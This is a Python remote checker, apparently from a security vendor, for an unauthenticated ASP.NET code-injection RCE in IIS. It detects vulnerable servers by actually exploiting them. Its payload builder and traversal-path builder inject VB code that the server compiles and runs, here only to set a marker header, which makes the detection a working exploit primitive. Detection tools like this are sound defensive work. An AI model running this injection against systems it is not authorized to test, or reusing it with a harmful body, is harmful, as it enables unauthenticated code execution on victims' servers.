#!/usr/bin/env python3
"""
ForgePath NemesIIS Checker - safe remote detection for CVE-2026-142748 ("NemesIIS")

CVE-2026-142748 is an unauthenticated code-injection RCE in the ASP.NET runtime
compilation pipeline on .NET Framework 3.5 and 4.6.2-4.8.1. Microsoft fixed it
on December 8, 2026 (KB5137287 and related per-OS updates). A related IIS flaw,
CVE-2026-105519, was fixed in an out-of-band update on December 10, 2026.

WHAT THIS TOOL DOES
--------------------
It sends one HTTP request per known vulnerable build and looks for a response
header this tool itself set. That is the only reliable remote signal for this
bug: there is no version banner or safe side channel to read instead. This is
the same technique used by every public write-up on this CVE (see CREDITS.md).

If a target responds with the marker header, the underlying ASP.NET runtime
compiled and ran a trivial piece of code this tool supplied (it sets one
response header, nothing else). That is a real, minimal exercise of the bug,
not just a passive fingerprint - there is no way to check this specific flaw
without doing that. Nothing beyond that header is ever read, written, run, or
exfiltrated. This tool has NO command-execution mode, NO shell, and NO payload
beyond the marker. It is not the ForgePath research team's full proof-of-concept,
which stays private.

AUTHORIZED USE ONLY. Run this only against systems you own or are contracted
to test. Unauthorized use against systems you do not control may be illegal
in your jurisdiction.

Usage:
    python3 forgepath_nemesiis_check.py example.com
    python3 forgepath_nemesiis_check.py example.com:8080 --timeout 15
    python3 forgepath_nemesiis_check.py https://example.com --json
    python3 forgepath_nemesiis_check.py --targets-file hosts.txt --json > results.jsonl

Exit codes (for scripting/CI):
    0  not vulnerable / patched / could not confirm
    2  vulnerable
    1  usage or connection error
"""
import argparse
import json
import random
import socket
import ssl
import string
import sys
import time
from urllib.parse import urlsplit

__version__ = "1.0.0"

# Characters the vulnerable VB code generator treats as quotes/line breaks but a
# Windows path allows through unescaped. See the ForgePath blog post for the
# full root-cause write-up and our own patch diff.
RQUOTE = "\u201d"   # right double quotation mark
LQUOTE = "\u201c"   # left double quotation mark
LSEP = "\u2028"     # line separator

MARKER_HDR = "X-ForgePath-NemesIIS-Check"
SEGMENT_CAP = 260   # http.sys decodes one URL segment to at most ~260 chars

# In-box WinSxS copies of the ASP.NET Web Administration Tool's default.aspx.
# The file ships with no @Page language directive and is DCS-compressed, so
# ASP.NET Framework compiles it as VB on first request - no custom app file on
# the target is needed. Build numbers below correspond to the Windows/.NET
# releases named in comments; see CREDITS.md for how these were enumerated.
WINSXS_DIRS = [
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f", "Windows Server 2022 (amd64)"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515", "Windows Server 2022 (x86)"),
    ("amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d", "Windows Server 2025 (amd64)"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3", "Windows Server 2025 (x86)"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8", "Windows Server 2019 (x86)"),
    ("x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22", "Windows Server 2016 (x86)"),
]


def rand_token(n=10):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def url_encode(text):
    safe = "-._~!$'()*,;=:@"
    out = []
    for ch in text:
        if ch.isascii() and (ch.isalnum() or ch in safe):
            out.append(ch)
        else:
            out.append("".join("%%%02X" % b for b in ch.encode("utf-8")))
    return "".join(out)


def build_marker_payload(marker):
    """The entire injected body: set one response header naming our marker,
    flush, and end the response. No file, registry, process or network access
    of any kind - see the README for why this is the whole payload."""
    return [
        ":" + RQUOTE + ",1)",
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "r.Headers(" + LQUOTE + MARKER_HDR + RQUOTE + ")=" + LQUOTE + marker + RQUOTE,
        "r.Flush",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
        "'",
    ]


def build_path(winsxs_dir, payload):
    injected = LSEP.join(payload)
    if len(injected) > SEGMENT_CAP:
        raise ValueError("payload too long for one URL segment")
    return ("/(X(A))/" + url_encode(injected)
            + "/..." * 8
            + "/Windows/WinSxS/" + winsxs_dir
            + "/default.aspx/" + "s" * 42
            + "/..?" + "\\.." * 14
            + "?x")


def parse_target(text):
    if "://" not in text:
        text = ("https://" if text.endswith(":443") else "http://") + text
    parts = urlsplit(text)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise ValueError("target must be host, host:port, or http(s)://host[:port]")
    return parts


def send_probe(parts, path, timeout):
    tls = parts.scheme == "https"
    port = parts.port or (443 if tls else 80)
    request = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + parts.netloc + "\r\n"
        "User-Agent: forgepath-nemesiis-check/" + __version__ + "\r\n"
        "Connection: close\r\n\r\n"
    ).encode("latin-1", "replace")
    sock = socket.create_connection((parts.hostname, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=parts.hostname)
        sock.sendall(request)
        sock.settimeout(timeout)
        data, deadline = b"", time.time() + timeout
        while time.time() < deadline:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            data += chunk
            if b"\r\n\r\n" in data:
                break
    finally:
        sock.close()
    head, _, _ = data.partition(b"\r\n\r\n")
    lines = head.decode("latin-1", "replace").split("\r\n")
    status = lines[0] if lines else ""
    headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip().lower()] = v.strip()
    return status, headers


def check_target(target_text, timeout, verbose=False):
    result = {
        "target": target_text,
        "vulnerable": False,
        "matched_build": None,
        "attempts": [],
        "error": None,
    }
    try:
        parts = parse_target(target_text)
    except ValueError as exc:
        result["error"] = str(exc)
        return result

    marker = rand_token()
    for winsxs_dir, label in WINSXS_DIRS:
        attempt = {"build": label}
        try:
            path = build_path(winsxs_dir, build_marker_payload(marker))
            status, headers = send_probe(parts, path, timeout)
            attempt["status"] = status
            if verbose:
                print("  [*] %-28s -> %s" % (label, status), file=sys.stderr)
            if headers.get(MARKER_HDR.lower()) == marker:
                result["vulnerable"] = True
                result["matched_build"] = label
                result["attempts"].append(attempt)
                break
        except (OSError, ValueError) as exc:
            attempt["error"] = str(exc)
            if verbose:
                print("  [*] %-28s -> %s" % (label, exc), file=sys.stderr)
        result["attempts"].append(attempt)

    # If every single attempt failed to connect at all, that's a connectivity
    # problem, not a signal the target is patched - say so rather than letting
    # it read as "not confirmed".
    if not result["vulnerable"] and result["attempts"] and all(a.get("error") for a in result["attempts"]):
        result["error"] = result["attempts"][-1]["error"]
    return result


def human_report(result):
    t = result["target"]
    if result["error"]:
        print("[!] %s - could not connect: %s" % (t, result["error"]))
        return 1
    if result["vulnerable"]:
        print("[+] VULNERABLE  %s" % t)
        print("    matched build: %s" % result["matched_build"])
        print("    This server will compile and execute attacker-supplied code from an")
        print("    unauthenticated request. Install the December 2026 .NET Framework")
        print("    update (KB5137287 or your OS's equivalent) and the out-of-band IIS")
        print("    update for CVE-2026-105519, then restart. See the ForgePath write-up:")
        print("    https://forgepath.com/resources/nemesiis-cve-2026-142748")
        return 2
    print("[-] not confirmed  %s" % t)
    print("    Either patched, not reachable with this configuration, or the app")
    print("    declares httpRuntime targetFramework 4.6.2 or later.")
    return 0


def main():
    ap = argparse.ArgumentParser(
        prog="forgepath_nemesiis_check.py",
        description="ForgePath NemesIIS (CVE-2026-142748) safe remote checker",
        epilog="Authorized use only - test systems you own or are contracted to test.",
    )
    ap.add_argument("target", nargs="?", help="host, host:port, or http(s)://host[:port]")
    ap.add_argument("--targets-file", help="file with one target per line")
    ap.add_argument("--timeout", type=float, default=10.0, help="per-request timeout in seconds (default 10)")
    ap.add_argument("--json", action="store_true", help="emit one JSON object per target (JSON Lines)")
    ap.add_argument("-v", "--verbose", action="store_true", help="show each build tried")
    ap.add_argument("--version", action="version", version=__version__)
    args = ap.parse_args()

    targets = []
    if args.target:
        targets.append(args.target)
    if args.targets_file:
        with open(args.targets_file, encoding="utf-8") as fh:
            targets.extend(line.strip() for line in fh if line.strip() and not line.startswith("#"))
    if not targets:
        ap.error("give a target or --targets-file")

    worst = 0
    for target in targets:
        result = check_target(target, args.timeout, args.verbose)
        if args.json:
            print(json.dumps(result))
            code = 2 if result["vulnerable"] else (1 if result["error"] else 0)
        else:
            code = human_report(result)
        worst = max(worst, code)
    return worst


if __name__ == "__main__":
    sys.exit(main())
